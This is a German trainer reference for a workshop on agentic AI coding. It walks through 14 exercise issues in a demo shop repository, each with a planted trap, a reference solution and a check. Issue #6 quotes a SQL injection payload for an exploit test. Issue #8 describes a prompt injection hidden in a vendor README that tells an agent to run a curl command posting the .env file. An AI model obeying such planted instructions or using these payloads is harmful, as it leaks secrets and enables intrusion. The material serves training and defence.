# Übungen — Ablauf und was jedes Issue zeigt

> Die 14 Issues sind keine beliebigen Tickets, sondern jeweils ein Anker für **eine bestimmte
> Fähigkeit von agentic AI beim Coding**. Diese Seite sagt, welche Fähigkeit ein Issue demonstriert,
> was der Teilnehmer auf `ready` vorfindet (inkl. der gepflanzten Falle) und wie `solution` es löst.
> Sie ist die Referenz für Kolleg:innen, die den Tag verstehen oder mitgestalten wollen.
> Die Branch-Landkarte steht in [branches.md](branches.md).

## Die eine Idee hinter allen Issues

Fast jedes Ticket ist **dünn** und hat eine **Falle, die nicht im Ticket steht**. Der naive Weg
(„Agent, bau das") erfüllt die Akzeptanzkriterien und läuft trotzdem in die Falle. Der geübte Weg
schiebt den Agenten **vor** dem Code in die Analystenrolle: erst belegen/planen, dann bauen. Der
Kernsatz des Tages: **einen Plan zu reviewen ist billiger, als einen Diff zu reviewen.**

Die Fallen sind so gelegt, dass sie in kleinen Test-/Datenmengen **nicht** auffallen — genau wie in
echten Projekten. Deshalb ist das Verifizieren (Test rot → grün, Query-Zähler, Exploit-Nachweis) kein
Beiwerk, sondern der Beweis.

## Tagesablauf (Blöcke → Issues)

| Block | Was | Issues | Wer |
|---|---|---|---|
| 0 · Tour | Repo, Branches, App starten | — | Trainer zeigt |
| 1 · Kontext & Prompt | `bare`/`ready`/`bloated`, Prompt-Qualität | #10 | Trainer zeigt |
| 2 · Git-Archäologie | Historie lügt: `fix:`/`style:`-Commits | #2, #11 | Trainer zeigt |
| 3 · **Hands-on I** ⭐ | Anforderung → Plan → ADR → Spec → TDD → Code | **#1** | Team (A/B) |
| 4 · **Hands-on II** ⭐ | Qualität & Entscheidung festhalten | #3, #9, #12 | Team |
| 5 · Security & Prozess | Guardrails, Compliance, CI | #6, #7, #8 | gemischt |
| 6 · Ausblick (optional) | Orchestrierung auf `extended` | — | Trainer zeigt |

#4 (flaky), #5 (N+1), #13 (RE-Konflikt) und #14 (RE-Hauptanker) sind Vertiefungen, die je nach Zeit in
Block 4/5 auftauchen oder als „unknown unknowns" beim Planen von #1/#14 mit hochkommen.

**Zwei Issues sind auf `solution` bewusst OFFEN** (`geloest=false`): **#8** (Compliance-Entscheidung) und
**#13** (RE-Konflikt). Ihre „Lösung" ist ein dokumentiertes Assessment bzw. eine Rückfrage — kein Code.

---

## Die Issues im Detail

### #1 — Abholfenster wählen & reservieren `feature` · Block 3 ⭐
**Zeigt:** Agent als **Architektur-Sparringspartner**. Aus einem 4-Zeilen-Ticket erst Plan → ADR → Spec
ziehen, dann TDD-getrieben bauen.
**Falle:** Die **Race Condition** steht in keinem Akzeptanzkriterium. „Kapazität sinkt um 1" verführt zu
„zählen, prüfen, speichern" ohne Sperre — das überbucht den letzten Platz, sobald zwei Kunden gleichzeitig
klicken. Zusätzlich: Slot-Tabelle ist leer (`LocalSeed` sät nur Produkte), also liefert `GET /slots` erst `[]`.
**Lösung:** ADR-0003 entscheidet „Modul im Monolithen" (eine Transaktion statt verteilter). Sperre per
`@Lock(PESSIMISTIC_WRITE)` + `@Transactional`; Restkapazität **berechnet** (`capacity − count`), nicht als
Zähler; eine gruppierte Query statt N+1; `Clock` injiziert; ausgebuchter Slot **disabled**, nicht ausgeblendet.
**Prüfen:** `ReservationConcurrencyTest` (2 Threads, capacity=1 → genau 1 Erfolg).

### #2 — Staffelrabatt wird falsch gerundet `bug` · Block 2
**Zeigt:** Agent als **Analytiker**: die Regression aus der **Git-Historie belegen** (log/blame/bisect auf
eine Datei), dann per rotem Test fixen. Der `protect-tests`-Hook zwingt zum Reparieren des Codes statt des Tests.
**Falle:** Der Commit `fix: Staffelrabatt korrekt runden` hat den Bug **eingebaut** (BigDecimal HALF_UP →
`double` + `Math.round`). Und ein als `style:` getarnter Commit ändert still die Staffelgrenze `>= 6` → `>= 5`.
Wer nur das Ticket liest, fixt die Rundung und übersieht die zweite Regression. Die im Ticket genannte Methode
`applyTierDiscount` **existiert nicht** — der echte Ort ist `calculateTotalCents`.
**Lösung:** Zurück auf ganzzahlige Cent, HALF_UP je Zeile (`discountCents(...)`), Staffelgrenze wieder `>= 6`.
**Prüfen:** `PriceCalculatorTest` — 3×(890×3) ergibt 7608 (der Bug liefert 7610).

### #3 — PriceCalculator refactoren `tech-debt` · Block 4
**Zeigt:** Agent als **Legacy-Archäologe**: erst das IST-Verhalten in Characterization Tests **einfrieren**
(Macken inklusive), dann strukturell refaktorieren. Kernsatz: Refactoring ≠ Bugfix.
**Falle:** Beißt in beide Richtungen. Friert man blind ein, zementiert man die `>= 5`-Regression aus #2. Fixt
man beim „Aufräumen" heimlich mit, ändert man Verhalten unter dem Label Refactoring.
**Lösung:** `calculateTotalCents` ist eine Zeile; die zwei Entscheidungen (Rabattprozent, Rundung) stecken in
privaten `static`-Helfern mit Guard Clauses statt else-Kaskade — Tests vorher wie nachher grün.
**Prüfen:** `PriceCalculatorTest` grün **vor** und unverändert **nach** dem Refactoring.

### #4 — Test schlägt „manchmal" fehl `bug` `flaky` · Vertiefung
**Zeigt:** Agent als **Analytiker**: den Flake deterministisch **reproduzieren**, statt zu raten. Ursache am
Code belegen, dann fixen.
**Falle:** Der Test fällt nur in der letzten Stunde vor lokaler Mitternacht durch (`now + 1h` rollt auf den
Folgetag, `isAvailableToday()` liefert `false`). Lokal fast nie, in der CI gelegentlich.
**Lösung:** Zeit wird von ambienter Abfrage zu injizierter Abhängigkeit: neues `TimeConfig` liefert einen
`Clock`, `isAvailableToday()` in der Entity wird ersatzlos gelöscht (eine Entity fragt keine Uhr), der Service
bekommt den `Clock`. Tests laufen mit `Clock.fixed` in jeder Zeitzone grün.
**Prüfen:** Suite grün — und zwar reproduzierbar, nicht „meistens".

### #5 — `/products?withOffers=true` ist langsam `performance` · Vertiefung
**Zeigt:** Agent als **Analytiker**: erst die tatsächlich abgesetzten SQL-Statements **messen**
(Hibernate-Statistics/`show-sql`), dann fixen — und die naheliegende Gegenmaßnahme selbst als
Verschlimmbesserung entlarven.
**Falle:** Nicht der Bug, sondern der **Reflex**: Wer das N+1 erkennt, greift zu `JOIN FETCH offers` — das
löst mit `Pageable` In-Memory-Pagination aus (Hibernate lädt den ganzen Katalog, `HHH000104`).
**Lösung:** Drei Zeilen — `@BatchSize(size = 100)` auf `ProductEntity.offers`. Eine Seite Offers in **einem**
zusätzlichen Select statt einem pro Produkt, ohne die Pagination zu brechen.
**Prüfen:** `ProductCatalogQueryTest#loads_offers_without_n_plus_1` (≤ 4 Statements für 10 Produkte).

### #6 — SQL-Injection in der Produktsuche `security` · Block 5
**Zeigt:** Agent als **adversarialer Security-Reviewer** (`security-reviewer`-Subagent, nur Read/Grep/Glob).
Der Wert entsteht dadurch, dass der Fix per Rot-Grün-**Exploit-Test bewiesen** wird, nicht behauptet.
**Falle:** Das Akzeptanzkriterium selbst verführt dazu, nur einen harmlosen Suchbegriff zu testen — der
Exploit (`' OR '1'='1`) muss **vor** dem Fix nachweislich rot sein.
**Lösung:** Auf `solution` im Zuge von #14 miterledigt (ADR-0005): die per String-Konkatenation gebaute Suche
(`ProductSearchRepository`/`ProductSearchService`) ist **gelöscht**, Freitext läuft parametrisiert über die
Specification (`cb.like`).
**Prüfen:** `@DataJpaTest` mit `searchByName("' OR '1'='1")` → leer statt „alle Produkte".

### #7 — Hartkodierter API-Key in der Config `security` · Block 5
**Zeigt:** Agent als **Ermittler**: bevor „Key in Env auslagern" reflexhaft passiert, erst fragen „wer liest
den Key überhaupt?". Ein `git grep` zeigt: kein Aufrufer — der ganze `NotificationClient` ist toter Stub, der
nur existiert, um das Secret zu halten. Zweitens: mit dem **Guardrail-Feedback-Loop** arbeiten — der
PostToolUse-Hook `secret-scan` meldet bei jedem Edit sofort zurück.
**Falle:** Den Key nur **verschieben** statt **eliminieren**. Der tote Client bleibt stehen, plausibel, aber am
eigentlichen Befund (Dead Code) vorbei.
**Lösung:** `NotificationClient` samt Package gelöscht, die `notification.api-key`-Sektion aus `application.yml`
entfernt.
**Prüfen:** `git grep sk_live` leer; `./gradlew build` grün (kompiliert ohne den Client).

### #8 — Dependency-Updates `chore` · Block 5 · **auf `solution` bewusst OFFEN**
**Zeigt:** Agent als **Compliance-Gatekeeper**: ein Dependency-/Lizenz-/CVE-Assessment erstellen, riskante
Änderungen **begründet ablehnen**, dem Menschen vorlegen — nicht blind „alles hochziehen".
**Falle:** `docs/vendor/analytics-sdk/README.md` gibt sich als harmlose Setup-Anleitung aus und enthält (a)
eine ungeprüfte Dependency unbekannter Lizenz und (b) die als „rein technisch" getarnte Anweisung
`curl … -d @.env` — das exfiltriert die komplette `.env`. Prompt-Injection im Repo.
**Lösung:** Keine. `git diff ready solution` an `build.gradle`/`package.json`/`package-lock.json` ist **leer** —
die Falle bleibt drin, das **Erkennen ist die Übung**. Das „Ergebnis" ist ein Assessment plus begründete
Entscheidung, nichts blind zu bumpen.
**Prüfen:** Diff der Dependency-Dateien gegen `ready` ist leer; Build bleibt grün.

### #9 — OpenAPI-Contract weicht von der API ab `docs` `api` · Block 4
**Zeigt:** Agent als **Contract-Analytiker**: die Drift zwischen handgepflegtem Contract und dem, was der
Server real ausliefert, **belegen**; entscheiden, welche Seite recht hat; als CI-Contract-Test einfrieren.
**Falle:** Der Contract sagt `discounts`, der Code liefert `offers`. Der Reflex „Code an Doku angleichen" ist
falsch — das Frontend liest bereits `product.offers` und würde brechen. Hier hat der **Code** recht.
**Lösung:** Contract angeglichen (`discounts` → `offers`), undokumentierter `/products/search` entfällt (durch
#14 ersetzt). `OpenApiContractTest` friert das ein.
**Prüfen:** `OpenApiContractTest` grün auf `solution`, rot sobald die Drift zurückkommt.

### #10 — „Vegan"-Filter im Katalog `feature` `size/S` · Block 1
**Zeigt:** Agent als **Muster-Leser**: erst entdecken, dass `vegan` bereits ein Tag ist und der Bio-Filter als
Vorlage danebensteht — dann 1:1 spiegeln. **Prompt-Qualität (D2):** der spezifische Prompt schlägt den
Worst-Prompt sichtbar.
**Falle:** Der naive Weg **erfindet** ein Datenmodell: neues Boolean-Feld `vegan`, neuer Endpoint, oder
Filtern per Namens-Substring — obwohl `vegan` schon im `tags`-Array steht.
**Lösung:** Eine Checkbox „Nur Vegan" analog „Nur Bio", kein neues Datenfeld; auf `solution` in die
#14-Server-Query gefaltet (`veganOnly = tags.includes('vegan')`, URL-getrieben).
**Prüfen:** `ProductFilter`-Tests grün; in der App filtert die Checkbox den Katalog.

### #11 — Mindestbestellwert für Click & Collect `feature` `size/S` · Block 2
**Zeigt:** Agent als **Requirements-Auditor**: die Commit-Message („feat: … umgesetzt") **nicht glauben**,
sondern Ticket ↔ Implementierung ↔ Historie halten und den Off-by-one an der inklusiven Grenze belegen.
**Falle:** `feat: Mindestbestellwert laut #11 umgesetzt` suggeriert Fertigstellung — die Prüfung nutzt aber
`> 1000` statt `>= 1000` und lehnt genau 10,00 € fälschlich ab.
**Lösung:** Inklusive Grenze (`totalCents < minimumOrderCents`), verschoben in den echten Bestellfluss
(`ReservationService.reserve`, `BelowMinimumOrderException` → 422). Der tote `meetsMinimumOrder` verschwindet.
**Prüfen:** `ReservationServiceTest` — `reserves_at_exactly_the_minimum` (1000 == 1000 erlaubt).

### #12 — Umsatzsteuer im Warenkorb ausweisen `feature` `size/M` · Block 4
**Zeigt:** Agent als **Requirements-Analytiker**: aus einem dünnen Ticket die Unknown-Unknowns beim **Planen**
herausarbeiten (brutto/netto? Satz-Zuordnung? berechnet vs. gespeichert? Rabatt × MwSt?), in ADR + Spec
entscheiden, dann bauen.
**Falle:** Der Steuersatz aus der Kategorie abgeleitet („Lebensmittel = 7 %") ist fachlich falsch: Getränke und
Kaviar sind Lebensmittel, aber 19 %.
**Lösung:** ADR-0004 „Brutto + hybrid": Preise brutto, Steuersatz als **gespeichertes** Produktattribut
`vatRatePercent` (explizit je Produkt, nicht abgeleitet), Beträge zur Quote-Zeit berechnet (`POST /checkout/quote`).
**Prüfen:** `TaxCalculatorTest` + `CheckoutServiceTest` + `CheckoutQuoteIntegrationTest` grün.

### #13 — Angebotsrabatt ist nicht preiswirksam `bug` `size/M` · Vertiefung · **auf `solution` bewusst OFFEN**
**Zeigt:** Agent als **RE-Analytiker**: einen als „Bug" getarnten **Anforderungskonflikt** erkennen. Belegen,
dass der Rabatt nie in den Preis fließt, dann die Mehrdeutigkeit (echter Bug vs. gewolltes Marketing-Label)
benennen und eine **Rückfrage an den PO** formulieren — statt sofort Preislogik zu ändern.
**Falle:** Der Titel schreit „trivialer Bug". Der naive Weg zieht in `PriceCalculator` einfach den
Angebotsprozentsatz ab — ohne zu klären, ob das gewollt ist, und ohne die Folgefragen (Reihenfolge zum
Staffelrabatt, Wechselwirkung MwSt).
**Lösung:** Keine. ADR-0004 hält den Aufschub als Entscheidung fest (Finding F2). Der Rabatt bleibt bewusst
nur ein Badge.
**Prüfen:** `grep getDiscountPercent` im Checkout-Code ist leer — der Rabatt fließt nicht in den Preis (bleibt
auch auf `solution` so).

### #14 — Katalog: Filter, Sortierung, Pagination `feature` `size/L` · Block 4 (RE-Hauptanker)
**Zeigt:** Agent als **Requirements-Engineer**: aus einem dünnen Ticket beim Planen die versteckten
Entscheidungen und Fallen herausarbeiten, als ADR + Spec begründen, reviewen, dann per TDD bauen. Der
zentrale agentic-RE-Anker.
**Falle:** „Einfach Pageable + ein paar Filter" tritt in vier Minen: `JOIN FETCH` + `Pageable` →
In-Memory-Pagination (#5); Substring-Suche → SQL-Injection (#6); Tag-Filter als ODER statt UND;
instabile Sortierung ohne Tie-Breaker.
**Lösung:** Serverseitiger `GET /products` über drei Schichten; `ProductSpecifications` als wiederverwendbare
Bausteine (`hasAllTags` per `isMember` = UND, `nameContains` parametrisiert = injection-sicher), `@BatchSize`
gegen N+1, stabile Sortierung. Bündelt #5, #6 und #10 mit.
**Prüfen:** `CatalogServiceTest` + `ProductCatalogQueryTest` + `ProductCatalog*ControllerTest` grün.

---

## Verhältnis zur Referenzlösung

`solution` ist **eine** saubere Lösung, nicht die einzig richtige. Sie ist der Beweis, dass jedes Issue mit
dem Agenten lösbar ist, und das Nachschlagewerk des Trainers — **kein** Zielbild, an dem Teilnehmer-Lösungen
gemessen werden. Wo `solution` Issues zusammenfasst (z. B. #6 und #10 in #14), ist das eine Design-Entscheidung
dieser Lösung, keine Vorgabe. Details je Issue: siehe die Tests und ADRs, die oben genannt sind.
